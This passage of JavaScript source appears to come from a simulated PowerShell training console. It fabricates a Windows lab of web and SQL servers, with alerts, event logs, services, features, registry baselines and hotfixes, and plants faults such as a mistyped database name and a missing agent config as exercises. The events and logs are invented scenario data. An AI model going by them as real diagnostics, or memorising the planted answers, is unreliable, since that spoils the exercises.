      ['web.config', WEBCONFIG, 1120], ['wwwroot\\index.html', '<h1>LabApp 2.4</h1>', 2310], ['wwwroot\\site.css', 'body{font-family:sans-serif}', 18432], ['Release-notes.txt', 'LabApp 2.4: faster reports page, fixed date sorting.', 912]];
    deploy.forEach(function (f) { file('C:\\Lab\\Deploy\\LabApp-2.4\\' + f[0], f[1], 3, f[2]); });
    file('C:\\Lab\\Certs\\lab-web01-2027.pfx', '[binary certificate file: CN=lab-web01.lab.local, valid 13 months, protected by a password]', 0, 3584);
    file('C:\\Lab\\Certs\\README.txt', 'lab-web01-2027.pfx is the renewed LabApp certificate for LAB-WEB01.\r\nIts password is in the vault as LabPfxPassword.\r\n', 0);
    file('C:\\Lab\\Alerts\\LAB-WEB02-disk.txt', ['SolarWinds alert (copied from the alert email)', '', 'Alert:      Volume C:\\ on LAB-WEB02 is over 90% used', 'Node:       LAB-WEB02', 'Volume:     C:\\', 'Percent used: 93%   (threshold 90%)',
      'Triggered:  ' + isoDay(today) + ' 06:15', 'Status:     Active, not acknowledged'].join('\r\n') + '\r\n', 0);
    file('C:\\Lab\\Alerts\\LAB-WEB02-LabApp.txt', ['SolarWinds alert (copied from the alert email)', '', 'Alert:      HTTP monitor "LabApp" is down', 'Node:       LAB-WEB02', 'Check:      GET http://lab-web02:8080/  expected 200, got 503',
      'Triggered:  ' + isoDay(today) + ' 07:42', 'Status:     Active, not acknowledged', 'Note:       LabApp on LAB-WEB01 is up.'].join('\r\n') + '\r\n', 0);
    file('C:\\Lab\\Baseline\\baseline.csv', 'Setting,Path,Name,Expected\r\nDo not display last user name,HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System,DontDisplayLastUserName,1\r\nMachine inactivity limit (seconds),HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System,InactivityTimeoutSecs,900\r\n', 5);
    var inc = isoDay(daysAgo(2));
    if (!fs['c:\\lab\\incidents']) dir('C:\\Lab\\Incidents', 2);
    file('C:\\Lab\\Incidents\\INC-reports-down.csv', ['Time,Source,Server,What',
      inc + ' 07:31,System log,LAB-WEB01,"Event 2013: The C: disk is at or near capacity"',
      inc + ' 06:15,SolarWinds,LAB-WEB01,"Volume C:\\ over 90% used"',
      inc + ' 00:55,Change ticket #77,LAB-WEB01,"Troubleshooting: set LogLevel to Debug in LabApp appsettings.json"',
      inc + ' 08:25,User report,LAB-WEB01,"Reports page works again"',
      inc + ' 07:28,User report,LAB-WEB01,"Reports page shows an error"',
      inc + ' 01:10,App log folder,LAB-WEB01,"Debug logging writing about 600 MB an hour to C:\\LabApp\\Logs"',
      inc + ' 08:05,Change ticket #77,LAB-WEB01,"Set LogLevel back to Information; moved debug logs to the archive share"',
      inc + ' 07:35,IIS log,LAB-WEB01,"HTTP 500 on /reports/ (the app could not write its log file)"',
      inc + ' 08:20,SolarWinds,LAB-WEB01,"Volume alert cleared (C:\\ at 61% used)"'].join('\r\n') + '\r\n', 2);
    // LAB-WEB02 and LAB-SQL01: their own C: drives, reached as \\SERVER\C$
    ['LAB-WEB02', 'LAB-SQL01'].forEach(function (h) { dir('\\\\' + h, 200); dir('\\\\' + h + '\\C$', 200); });
    ['inetpub', 'inetpub\\LabApp', 'inetpub\\LabApp\\reports', 'inetpub\\logs', 'inetpub\\logs\\LogFiles', 'inetpub\\logs\\LogFiles\\W3SVC2', 'inetpub\\wwwroot'].forEach(function (d) { dir('\\\\LAB-WEB02\\C$\\' + d, 30); });
    file('\\\\LAB-WEB02\\C$\\inetpub\\LabApp\\index.html', '<!DOCTYPE html><html><head><title>LabApp</title></head><body><h1>LabApp</h1></body></html>\r\n', 20);
    file('\\\\LAB-WEB02\\C$\\inetpub\\LabApp\\web.config', WEBCONFIG, 20);
    file('\\\\LAB-WEB02\\C$\\inetpub\\LabApp\\appsettings.json', APPSETTINGS('LabAp', '2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D5E'), 0);
    file('\\\\LAB-WEB02\\C$\\inetpub\\LabApp\\appsettings.json.bak', APPSETTINGS('LabApp', '2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D5E'), 6);
    file('\\\\LAB-WEB02\\C$\\inetpub\\LabApp\\reports\\web.config', REPORTS_GOOD, 20);
    file('\\\\LAB-WEB02\\C$\\inetpub\\wwwroot\\iisstart.htm', '<html><body>IIS</body></html>', 300);
    for (var i = 0; i < 45; i++) {
      var d = daysAgo(i);
      file('\\\\LAB-WEB02\\C$\\inetpub\\logs\\LogFiles\\W3SVC2\\u_ex' + ymd(d) + '.log', iisLog(d, '10.10.20.22', [ok('08:00:00', '/', '10.10.30.15')]), i, 471859200);
    }
    ['Backup', 'SQLData', 'Lab'].forEach(function (d) { dir('\\\\LAB-SQL01\\C$\\' + d, 30); });
    ['LAB-WEB02', 'LAB-SQL01'].forEach(function (h) { ['Lab', 'Lab\\Notes', 'Lab\\Logs', 'Lab\\Reports', 'Lab\\Scripts', 'Temp', 'ProgramData', 'Users', 'Users\\Test', 'Windows', 'Windows\\Temp'].forEach(function (d) { if (!fs[('\\\\' + h + '\\C$\\' + d).toLowerCase()]) dir('\\\\' + h + '\\C$\\' + d, 60); }); });
    file('\\\\LAB-SQL01\\C$\\Backup\\LabReports_FULL_' + isoDay(daysAgo(9)).replace(/-/g, '') + '.bak', '[SQL Server backup of LabReports]', 9, 412090368);
    file('\\\\LAB-SQL01\\C$\\Backup\\LabApp_FULL_' + isoDay(daysAgo(0)).replace(/-/g, '') + '.bak', '[SQL Server backup of LabApp]', 0, 1288490188);
    return fs;
  };

  // On another server, show its own paths as C:\... (as remoting does), not \\SERVER\C$\...
  function localPathOn(session, p) {
    var h = curHost(session); if (h === COMPUTER || typeof p !== 'string') return p;
    var pre = '\\\\' + h.toLowerCase() + '\\';
    if (p.toLowerCase().indexOf(pre) === 0) { var rest = p.substr(pre.length); var m = /^([a-z])\$(.*)$/i.exec(rest); if (m) return m[1].toUpperCase() + ':' + (m[2] || '\\'); }
    return p;
  }
  var _emitTextSA = Session.prototype.emitText;
  Session.prototype.emitText = function (text, cls) {
    var h = curHost(this);
    if (h !== COMPUTER && typeof text === 'string') text = text.replace(new RegExp('\\\\\\\\' + h + '\\\\([A-Za-z])\\$', 'gi'), function (m, d) { return d.toUpperCase() + ':'; });
    return _emitTextSA.call(this, text, cls);
  };
  var _selectStringSA = COMMANDS['select-string'].impl;
  COMMANDS['select-string'].impl = function (b, input, ctx) {
    var self = this, r = _selectStringSA.call(this, b, input, ctx), h = curHost(this);
    if (h !== COMPUTER) toArr(r).forEach(function (o) { if (o && o.__type === 'MatchInfo') { if (o.Path) o.Path = localPathOn(self, o.Path); if (o.__line) o.__line = o.__line.replace(new RegExp('^\\\\\\\\' + h + '\\\\([A-Za-z])\\$', 'i'), function (m, d) { return d.toUpperCase() + ':'; }); } });
    return r;
  };
  var _itemObjSA = Session.prototype.itemObj;
  Session.prototype.itemObj = function (nd) {
    var o = _itemObjSA.call(this, nd), self = this;
    if (curHost(this) !== COMPUTER) ['FullName', 'DirectoryName', '__parent'].forEach(function (k) { if (o[k] !== undefined) o[k] = localPathOn(self, o[k]); });
    return o;
  };
  var _fileHashSA = COMMANDS['get-filehash'].impl;
  COMMANDS['get-filehash'].impl = function (b, input, ctx) {
    var self = this, r = _fileHashSA.call(this, b, input, ctx);
    toArr(r).forEach(function (o) { if (o && o.Path) o.Path = localPathOn(self, o.Path); });
    return r;
  };

  // ---- per-server services ----
  function hostServices(h) {
    var list = makeServices();
    function set(n, st, start) { var s = list.filter(function (x) { return x.Name === n; })[0]; if (s) { s.Status = st; if (start) s.StartType = start; s.CanStop = st === 'Running'; } }
    function drop(n) { list = list.filter(function (x) { return x.Name !== n; }); }
    function add(n, dn, st, start) { list.push({ __type: 'Service', Status: st, Name: n, DisplayName: dn, StartType: start, ServiceName: n, MachineName: h, CanStop: st === 'Running' }); }
    if (h === 'LAB-WEB02') { set('LabAgent', 'Running'); drop('MSSQLSERVER'); }
    if (h === 'LAB-SQL01') { drop('W3SVC'); drop('WAS'); set('LabAgent', 'Running'); set('MSSQLSERVER', 'Running', 'Automatic'); add('SQLSERVERAGENT', 'SQL Server Agent (MSSQLSERVER)', 'Running', 'Automatic'); add('SQLBrowser', 'SQL Server Browser', 'Stopped', 'Disabled'); }
    list.forEach(function (s) { s.MachineName = h; });
    return list;
  }
  Object.defineProperty(Session.prototype, 'services', {
    configurable: true,
    get: function () {
      var h = curHost(this);
      if (h === COMPUTER || !labHost(h)) return this._services;
      this._hostSvc = this._hostSvc || {};
      if (!this._hostSvc[h]) this._hostSvc[h] = hostServices(h);
      return this._hostSvc[h];
    },
    set: function (v) { this._services = v; }
  });
  var _getService = COMMANDS['get-service'].impl;
  COMMANDS['get-service'].impl = function (b, input, ctx) {
    var self = this;
    if (!b.has('ComputerName')) return _getService.call(this, b, input, ctx);
    return eachHost(this, b, 'Get-Service', function (h) { return toArr(_getService.call(self, b, input, ctx)).map(function (x) { if (!x || x.__type !== 'Service') return x; var c = {}; for (var k in x) c[k] = x[k]; c.MachineName = h; Object.defineProperty(c, '__orig', { value: x, enumerable: false }); return c; }); });
  };
  function agentConfigOk(s) { return !!s.fs['c:\\programdata\\labagent\\agent.config']; }
  ['start-service', 'restart-service'].forEach(function (cn) {
    var base = COMMANDS[cn].impl;
    COMMANDS[cn].impl = function (b, input, ctx) {
      var self = this, names = toArr(b.get('Name', 0) || []).map(toStr).concat(flat(input || []).filter(function (x) { return x && x.__type === 'Service'; }).map(function (x) { return x.Name; }));
      if (curHost(this) === COMPUTER && !b.sw('WhatIf') && names.some(function (n) { return /^labagent$/i.test(n); }) && !agentConfigOk(this)) {
        this.addEvent(COMPUTER, 'System', 'Error', 'Service Control Manager', 7024, 'The Lab Monitoring Agent service terminated with the following service-specific error: The system cannot find the file specified.');
        this.addEvent(COMPUTER, 'Application', 'Error', 'LabAgent', 1001, 'LabAgent could not read its configuration file C:\\ProgramData\\LabAgent\\agent.config: the file was not found. The service is stopping.');
        throw new PSError((cn === 'start-service' ? 'Start-Service' : 'Restart-Service') + " : Service 'Lab Monitoring Agent (LabAgent)' cannot be started due to the following error: Cannot start service LabAgent on computer '.'.");
      }
      return base.call(this, b, input, ctx);
    };
  });

  // ---- events: per server, with -FilterHashtable ----
  Session.prototype.addEvent = function (host, log, level, source, id, msg, when) {
    this._extraEvents = this._extraEvents || [];
    this._extraEvents.unshift({ host: host, log: log.toLowerCase(), level: level, source: source, id: id, msg: msg, time: when || new Date() });
  };
  function minsAgo(m) { return new Date(Date.now() - m * 60000); }
  function plantedEvents(h, log) {
    var e = [];
    function ev(level, source, id, msg, mins) { e.push({ level: level, source: source, id: id, msg: msg, time: minsAgo(mins) }); }
    if (h === 'LAB-WEB01' && log === 'system') {
      ev('Error', 'Service Control Manager', 7031, 'The Lab Monitoring Agent service terminated unexpectedly. It has done this 3 time(s). The following corrective action will be taken in 60000 milliseconds: Restart the service.', 41);
      ev('Error', 'Service Control Manager', 7031, 'The Lab Monitoring Agent service terminated unexpectedly. It has done this 2 time(s). The following corrective action will be taken in 60000 milliseconds: Restart the service.', 102);
      ev('Error', 'Service Control Manager', 7031, 'The Lab Monitoring Agent service terminated unexpectedly. It has done this 1 time(s). The following corrective action will be taken in 60000 milliseconds: Restart the service.', 163);
      ev('Error', 'EventLog', 6008, 'The previous system shutdown at 3:12:44 AM on ' + fmtDate(daysAgo(5), 'M/d/yyyy') + ' was unexpected.', 60 * 24 * 5);
    }
    if (h === 'LAB-WEB01' && log === 'application') {
      ev('Error', 'LabAgent', 1001, 'LabAgent could not read its configuration file C:\\ProgramData\\LabAgent\\agent.config: the file was not found. The service is stopping.', 41);
      ev('Error', 'LabAgent', 1001, 'LabAgent could not read its configuration file C:\\ProgramData\\LabAgent\\agent.config: the file was not found. The service is stopping.', 102);
      ev('Information', 'LabAgent', 1100, 'Deployment job "Agent update 3.2" (ran as LAB\\svc-deploy) renamed agent.config to install a new version, then failed before copying the new file in. Last good copy: agent.config.bak.', 170);
    }
    if (h === 'LAB-WEB02' && log === 'system') {
      ev('Error', 'Microsoft-Windows-WAS', 5002, "Application pool 'LabAppPool' is being automatically disabled due to a series of failures in the process(es) serving that application pool.", 58);
      ev('Warning', 'Microsoft-Windows-WAS', 5011, "A process serving application pool 'LabAppPool' suffered a fatal communication error with the Windows Process Activation Service. The process id was '5884'.", 59);
      ev('Warning', 'Microsoft-Windows-WAS', 5011, "A process serving application pool 'LabAppPool' suffered a fatal communication error with the Windows Process Activation Service. The process id was '5812'.", 60);
      ev('Information', 'Service Control Manager', 7036, 'The Windows Modules Installer service entered the stopped state.', 60 * 24 * 2);
    }
    if (h === 'LAB-WEB02' && log === 'application') {
      ev('Error', 'LabApp', 1000, 'LabApp failed to start: Cannot open database "LabAp" requested by the login. The login failed. Login failed for user \'LAB\\LAB-WEB02$\'.', 59);
      ev('Information', 'LabApp', 1200, 'Configuration loaded from C:\\inetpub\\LabApp\\appsettings.json (changed today at 07:31 by LAB\\svc-deploy).', 61);
    }
    if (h === 'LAB-SQL01' && log === 'application') {
      ev('Warning', 'SQLSERVERAGENT', 208, "SQL Server Scheduled Job 'LabReports - Nightly load' - Status: Failed - Invoked on: " + isoDay(daysAgo(1)) + ' 02:00:00 - Message: The job failed.', 60 * 20);
      ev('Information', 'MSSQLSERVER', 18265, 'Log was backed up. Database: LabApp, creation date(time): 2026/03/02(10:11:12), first LSN: 412:1880:1, last LSN: 412:2010:1.', 75);
    }
    return e;
  }
  Session.prototype.hostEvents = function (h, log) {
    var base = h === COMPUTER ? sampleEvents.call(this, log) : [];
    var extra = (this._extraEvents || []).filter(function (x) { return x.host === h && x.log === log; });
    var all = extra.concat(plantedEvents(h, log)).concat(base.filter(function (x) { return !(h === COMPUTER && x.id === 7000 && log === 'system'); }));
    if (h !== COMPUTER) all = all.concat([{ level: 'Information', source: 'EventLog', id: 6013, msg: 'The system uptime is ' + (h === 'LAB-WEB02' ? 1728912 : 3024155) + ' seconds.', time: minsAgo(500) }]);
    all.sort(function (a, c) { return c.time - a.time; });
    return all.map(function (x, i) { return { __type: 'EventRecord', TimeCreated: x.time, Id: x.id, LevelDisplayName: x.level, Level: ({ Critical: 1, Error: 2, Warning: 3, Information: 4 })[x.level], ProviderName: x.source, Message: x.msg, LogName: log.charAt(0).toUpperCase() + log.substr(1), MachineName: h.toLowerCase() + '.lab.local', RecordId: 48300 - i }; });
  };
  DEFAULT_PROPS.EventRecord = ['TimeCreated', 'Id', 'LevelDisplayName', 'Message'];
  def('Get-WinEvent', 'Reads event logs, newer and faster than Get-EventLog. Filter with -FilterHashtable.', function (b) {
    var self = this;
    if (b.has('ListLog')) return ['Application', 'Security', 'System', 'Windows PowerShell'].map(function (l) { return { __type: 'PSCustomObject', LogMode: 'Circular', MaximumSizeInBytes: 20971520, RecordCount: l === 'Security' ? 32014 : 4120, LogName: l }; });
    var fh = b.get('FilterHashtable'), logs, ids = null, provs = null, levels = null, start = null, end = null;
    if (fh && fh.__hash) {
      var g = function (k) { return fh.__data[k]; };
      logs = toArr(g('logname') || []).map(toStr);
      if (g('id') !== undefined) ids = toArr(g('id')).map(Number);
      if (g('providername') !== undefined) provs = toArr(g('providername')).map(wildToRe);
      if (g('level') !== undefined) levels = toArr(g('level')).map(Number);
      if (g('starttime') !== undefined) start = g('starttime'); if (g('endtime') !== undefined) end = g('endtime');
      if (!logs.length) throw new PSError('Get-WinEvent : The FilterHashtable needs a LogName, like @{ LogName = \'System\'; Id = 7031 }.');
    } else {
      logs = toArr(b.get('LogName', 0) || []).map(toStr);
      if (!logs.length) throw new PSError('Get-WinEvent needs a log name, like: Get-WinEvent -LogName System -MaxEvents 10');
    }
    var res = eachHost(this, b, 'Get-WinEvent', function (h) {
      var ev = [];
      logs.forEach(function (lg) {
        var l = lg.toLowerCase();
        if (l === 'security') throw new PSError('Get-WinEvent : Attempted to perform an unauthorized operation. (The Security log needs a window opened with Run as administrator. Try it on your lab machine.)');
        if (l !== 'system' && l !== 'application') throw new PSError('Get-WinEvent : There is not an event log on the ' + h.toLowerCase() + ' computer that matches "' + lg + '".');
        ev = ev.concat(self.hostEvents(h, l));
      });
      if (ids) ev = ev.filter(function (e) { return ids.indexOf(e.Id) >= 0; });
      if (provs) ev = ev.filter(function (e) { return provs.some(function (r) { return r.test(e.ProviderName); }); });
      if (levels) ev = ev.filter(function (e) { return levels.indexOf(e.Level) >= 0; });
      if (start) ev = ev.filter(function (e) { return e.TimeCreated >= start; });
      if (end) ev = ev.filter(function (e) { return e.TimeCreated <= end; });
      ev.sort(function (a, c) { return c.TimeCreated - a.TimeCreated; });
      return ev;
    });
    if (b.has('MaxEvents')) res = res.slice(0, Number(b.get('MaxEvents')));
    if (!res.length) { this.nonTerm('Get-WinEvent : No events were found that match the specified selection criteria.', ctxFor(b)); return []; }
    return res;
  });

  // ---- Windows features: per server, three ways ----
  var FEATURES = [[0, 'Web Server (IIS)', 'Web-Server', 'IIS-WebServerRole'], [1, 'Web Server', 'Web-WebServer', 'IIS-WebServer'], [2, 'Common HTTP Features', 'Web-Common-Http', 'IIS-CommonHttpFeatures'],
    [3, 'Default Document', 'Web-Default-Doc', 'IIS-DefaultDocument'], [3, 'Static Content', 'Web-Static-Content', 'IIS-StaticContent'], [2, 'Health and Diagnostics', 'Web-Health', 'IIS-HealthAndDiagnostics'],
    [3, 'HTTP Logging', 'Web-Http-Logging', 'IIS-HttpLogging'], [3, 'Tracing', 'Web-Http-Tracing', 'IIS-HttpTracing'], [2, 'Security', 'Web-Security', 'IIS-Security'],
    [3, 'Request Filtering', 'Web-Filtering', 'IIS-RequestFiltering'], [3, 'Windows Authentication', 'Web-Windows-Auth', 'IIS-WindowsAuthentication'], [2, 'Application Development', 'Web-App-Dev', 'IIS-ApplicationDevelopment'],
    [3, 'ASP.NET 4.8', 'Web-Asp-Net45', 'IIS-ASPNET45'], [1, 'Management Tools', 'Web-Mgmt-Tools', 'IIS-WebServerManagementTools'], [2, 'IIS Management Console', 'Web-Mgmt-Console', 'IIS-ManagementConsole'],
    [2, 'IIS Management Scripts and Tools', 'Web-Scripting-Tools', 'IIS-ManagementScriptingTools'], [0, 'SMB 1.0/CIFS File Sharing Support', 'FS-SMB1', 'SMB1Protocol'],
    [0, 'Windows Server Backup', 'Windows-Server-Backup', 'WindowsServerBackup'], [0, 'Telnet Client', 'Telnet-Client', 'TelnetClient'], [0, 'Windows PowerShell', 'PowerShellRoot', 'MicrosoftWindowsPowerShellRoot'],
    [1, 'Windows PowerShell 5.1', 'PowerShell', 'MicrosoftWindowsPowerShell'], [1, 'Windows PowerShell ISE', 'PowerShell-ISE', 'MicrosoftWindowsPowerShellISE'], [0, 'Microsoft Defender Antivirus', 'Windows-Defender', 'Windows-Defender']];
  var WEB_FEATS = ['Web-Server', 'Web-WebServer', 'Web-Common-Http', 'Web-Default-Doc', 'Web-Static-Content', 'Web-Health', 'Web-Http-Logging', 'Web-Security', 'Web-Filtering', 'Web-App-Dev', 'Web-Asp-Net45', 'Web-Mgmt-Tools', 'Web-Mgmt-Console', 'Web-Scripting-Tools'];
  Session.prototype.featureSet = function (h) {
    this._feats = this._feats || {};
    if (!this._feats[h]) {
      var on = ['PowerShellRoot', 'PowerShell', 'PowerShell-ISE', 'Windows-Defender'];
      if (h === 'LAB-WEB01') on = on.concat(WEB_FEATS, ['Web-Http-Tracing']);
      if (h === 'LAB-WEB02') on = on.concat(WEB_FEATS);
      if (h === 'LAB-SQL01') on = on.concat(['FS-SMB1', 'Windows-Server-Backup']);
      var set = {}; on.forEach(function (n) { set[n.toLowerCase()] = true; }); this._feats[h] = set;
    }
    return this._feats[h];
  };
  function featObj(f, on, h) {
    var o = { __type: 'Feature', DisplayName: f[1], Name: f[2], Installed: !!on, InstallState: on ? 'Installed' : 'Available', FeatureType: f[0] === 0 ? 'Role' : 'Role Service', Depth: f[0] + 1, PSComputerName: undefined };
    Object.defineProperty(o, '__disp', { value: new Array(f[0] * 4 + 1).join(' ') + '[' + (on ? 'X' : ' ') + '] ' + f[1], enumerable: false });
    Object.defineProperty(o, '__host', { value: h, enumerable: false });
    delete o.PSComputerName;
    return o;
  }
  DEFAULT_PROPS.Feature = [{ label: 'Display Name', get: function (o) { return o.__disp || o.DisplayName; } }, 'Name', { label: 'Install State', get: function (o) { return o.InstallState; } }];
  function findFeat(n) { return FEATURES.filter(function (f) { return f[2].toLowerCase() === toStr(n).toLowerCase() || f[3].toLowerCase() === toStr(n).toLowerCase(); })[0]; }
  def('Get-WindowsFeature', 'Lists the Windows Server roles and features, and whether each is installed. Add -ComputerName to ask another server.', function (b) {
    var self = this, name = b.get('Name', 0);
    return eachHost(this, b, 'Get-WindowsFeature', function (h) {
      var set = self.featureSet(h), list = FEATURES;
      if (name !== undefined) { var r = toArr(name).map(wildToRe); list = list.filter(function (f) { return r.some(function (x) { return x.test(f[2]); }); }); }
      return list.map(function (f) { return featObj(f, set[f[2].toLowerCase()], h); });
    });
  });
  function featureChange(install) {
    var cmdName = install ? 'Install-WindowsFeature' : 'Uninstall-WindowsFeature';
    return function (b) {
      var self = this, names = toArr(b.get('Name', 0) || []);
      if (!names.length) throw new PSError(cmdName + ' needs a feature name, like: ' + cmdName + ' -Name Web-Http-Tracing');
      return eachHost(this, b, cmdName, function (h) {
        var set = self.featureSet(h), changed = [], restart = false;
        names.forEach(function (n) {
          var f = findFeat(n);
          if (!f) throw new PSError(cmdName + " : ArgumentNotValid: The role, role service, or feature name is not valid: '" + toStr(n) + "'. The name was not found.");
          var k = f[2].toLowerCase();
          if (!!set[k] === install) return;
          if (b.sw('WhatIf')) { self.emitText('What if: Continue with ' + (install ? 'installation' : 'removal') + ' of ' + f[1] + ' on ' + h + '?'); return; }
          if (install) { set[k] = true; if (k === 'web-http-tracing' && b.sw('IncludeManagementTools')) set['web-mgmt-console'] = true; } else delete set[k];
          if (k === 'fs-smb1') restart = true;
          changed.push(f[1]);
        });
        if (b.sw('WhatIf')) return [];
        return { __type: 'FeatureResult', Success: true, 'Restart Needed': restart ? 'Yes' : 'No', 'Exit Code': changed.length ? (restart ? 'SuccessRestartRequired' : 'Success') : 'NoChangeNeeded', 'Feature Result': changed };
      });
    };
  }
  def('Install-WindowsFeature', 'Installs a Windows Server role or feature. Add -ComputerName to install it on another server.', featureChange(true));
  def('Uninstall-WindowsFeature', 'Removes a Windows Server role or feature. Some need a restart afterward.', featureChange(false));
  DEFAULT_PROPS.FeatureResult = ['Success', 'Restart Needed', 'Exit Code', 'Feature Result'];
  def('dism', 'Deployment Image Servicing and Management: lists, enables and disables Windows features (an older program; its output is text).', function (b) {
    var a = appArgs(this, b).map(function (x) { return x.replace(/^-/, '/'); }), lower = a.map(function (x) { return x.toLowerCase(); });
    var h = curHost(this), set = this.featureSet(h);
    var head = ['', 'Deployment Image Servicing and Management tool', 'Version: 10.0.20348.681', '', 'Image Version: 10.0.20348.2849', ''];
    if (lower.indexOf('/online') < 0) return head.concat(['Error: 87', '', 'The practice console runs DISM against the running system: add /online, like  dism /online /get-features']);
    var fname = (lower.filter(function (x) { return /^\/featurename:/.test(x); })[0] || '').replace(/^\/featurename:/, '');
    var f = fname ? findFeat(fname) : null;
    if (lower.indexOf('/get-features') >= 0) {
      var out = head.concat(['Features listing for package : Microsoft-Windows-Foundation-Package~31bf3856ad364e35~amd64~~10.0.20348.1', '']);
      FEATURES.forEach(function (x) { out.push('Feature Name : ' + x[3], 'State : ' + (set[x[2].toLowerCase()] ? 'Enabled' : 'Disabled'), ''); });
      return out.concat(['The operation completed successfully.']);
    }
    if (lower.indexOf('/get-featureinfo') >= 0) {
      if (!f) return head.concat(['Error: 0x800f080c', '', 'Feature name ' + fname + ' is unknown.', 'A Windows feature name was not recognized.', 'Use the /Get-Features option to find the name of the feature in the image and try the command again.']);
      return head.concat(['Feature Information:', '', 'Feature Name : ' + f[3], 'Display Name : ' + f[1], 'Description : ' + f[1], 'Restart Required : Possible', 'State : ' + (set[f[2].toLowerCase()] ? 'Enabled' : 'Disabled'), '', 'The operation completed successfully.']);
    }
    var en = lower.indexOf('/enable-feature') >= 0, dis = lower.indexOf('/disable-feature') >= 0;
    if (en || dis) {
      if (!f) return head.concat(['Error: 0x800f080c', '', 'Feature name ' + fname + ' is unknown.', 'Use dism /online /get-features to find the exact name.']);
      if (en) set[f[2].toLowerCase()] = true; else delete set[f[2].toLowerCase()];
      return head.concat([(en ? 'Enabling' : 'Disabling') + ' feature(s)', '[==========================100.0%==========================]', 'The operation completed successfully.']);
    }
    return head.concat(['Error: 87', '', 'Try one of: /get-features, /get-featureinfo /featurename:NAME, /enable-feature /featurename:NAME, /disable-feature /featurename:NAME']);
  }, { app: true });

  // ---- per-server registry (pending reboots, baseline settings) ----
  var _registrySA = Session.prototype.registry;
  Session.prototype.registry = function () {
    var h = curHost(this);
    var base = (function (s) { var keep = s._reg; s._reg = null; var r; if (h === COMPUTER && keep) { s._reg = keep; return keep; } r = _registrySA.call(s); if (h === COMPUTER) return r; s._reg = keep; return r; })(this);
    function key(r, p, vals) { r[p.toLowerCase()] = { path: p, values: vals || [] }; }
    function setv(r, p, n, v, t) { var k = r[p.toLowerCase()]; var ex = k.values.filter(function (x) { return x[0] === n; })[0]; if (ex) ex[1] = v; else k.values.push([n, v, t || 'DWord']); }
    function delv(r, p, n) { var k = r[p.toLowerCase()]; k.values = k.values.filter(function (x) { return x[0] !== n; }); }
    var SYS = 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System', CV = 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion';
    function common(r) {
      if (r[(CV + '\\WindowsUpdate').toLowerCase()]) return;
      key(r, CV + '\\Component Based Servicing'); key(r, CV + '\\WindowsUpdate'); key(r, CV + '\\WindowsUpdate\\Auto Update');
      key(r, 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Session Manager', [['BootExecute', ['autocheck autochk *'], 'MultiString']]);
      key(r, 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa', [['LmCompatibilityLevel', 5, 'DWord'], ['RestrictAnonymous', 1, 'DWord']]);
      setv(r, SYS, 'InactivityTimeoutSecs', 900);
      setv(r, SYS, 'DontDisplayLastUserName', 1);
    }
    if (h === COMPUTER) { common(base); return base; }
    this._hostReg = this._hostReg || {};
    if (!this._hostReg[h]) {
      var r = base; common(r);
      if (h === 'LAB-WEB02') { key(r, CV + '\\Component Based Servicing\\RebootPending'); delv(r, SYS, 'InactivityTimeoutSecs'); }
      if (h === 'LAB-SQL01') { setv(r, SYS, 'DontDisplayLastUserName', 0); }
      this._hostReg[h] = r;
    }
    return this._hostReg[h];
  };
  var _seceditInfSA = seceditInf;
  seceditInf = function (session) {
    var k = session.regGet('HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System');
    var gv = function (n) { var v = k.values.filter(function (x) { return x[0] === n; })[0]; return v ? v[1] : ''; };
    var extra = 'MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\DontDisplayLastUserName=4,' + gv('DontDisplayLastUserName') + '\r\n' +
      (gv('InactivityTimeoutSecs') !== '' ? 'MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\InactivityTimeoutSecs=4,' + gv('InactivityTimeoutSecs') + '\r\n' : '');
    return _seceditInfSA(session).replace('[Version]', extra + '[Version]');
  };

  // ---- updates, reboots, boot times and disks per server ----
  var KBS = [['Update', 'KB5011497', 120], ['Security Update', 'KB5031364', 45], ['Security Update', 'KB5032198', 30], ['Update', 'KB5034439', 12], ['Security Update', 'KB5035857', 2]];
  def('Get-HotFix', 'Lists the Windows updates installed. Add -ComputerName to ask other servers.', function (b) {
    var id = b.get('Id', 0);
    var res = eachHost(this, b, 'Get-HotFix', function (h) {
      var list = KBS.filter(function (k) { if (h === 'LAB-SQL01') return k[2] > 25; return true; });
      return list.map(function (k) { var d = daysAgo(k[2], 3); d.setHours(0, 0, 0, 0); return { __type: 'HotFix', Source: h, Description: k[0], HotFixID: k[1], InstalledBy: 'NT AUTHORITY\\SYSTEM', InstalledOn: d }; });
    });
    if (id !== undefined) { var want = toArr(id).map(function (x) { return toStr(x).toUpperCase(); }); res = res.filter(function (x) { return want.indexOf(x.HotFixID) >= 0; }); if (!res.length) this.nonTerm('Get-HotFix : Cannot find the requested hotfix on the computer. Verify the input and run the command again.', ctxFor(b)); }
    return res;
  });
  DEFAULT_PROPS.HotFix = ['Source', 'Description', 'HotFixID', 'InstalledBy', 'InstalledOn'];
  Session.prototype.bootTime = function (h) {
    this._boot = this._boot || {};
    if (!this._boot[h]) { var d = daysAgo(h === 'LAB-WEB02' ? 20 : h === 'LAB-SQL01' ? 35 : 1); d.setHours(6, 12, 30, 0); this._boot[h] = d; }
    return this._boot[h];
  };
  Session.prototype.diskUse = function (h) {
    // Used and size in bytes for C: on a server. LAB-WEB02's IIS logs fill its disk.
    var GB = 1073741824, size = 106847793152, used;
    if (h === 'LAB-WEB02') { var pre = '\\\\lab-web02\\c$\\inetpub\\logs\\', logs = 0, fs = this.fs; Object.keys(fs).forEach(function (k) { if (k.indexOf(pre) === 0 && fs[k].type === 'file') logs += fs[k].size || 0; }); used = Math.round(72.5 * GB) + logs; }
    else if (h === 'LAB-SQL01') used = Math.round(44.2 * GB); else used = size - 44766584832;
    return { used: used, free: size - used, size: size };
  };
  var _cimSA = COMMANDS['get-ciminstance'].impl;
  COMMANDS['get-ciminstance'].impl = function (b, input, ctx) {
    var self = this, cls = toStr(b.get('ClassName', 0) || b.get('Class')).toLowerCase();
    return eachHost(this, b, 'Get-CimInstance', function (h) {
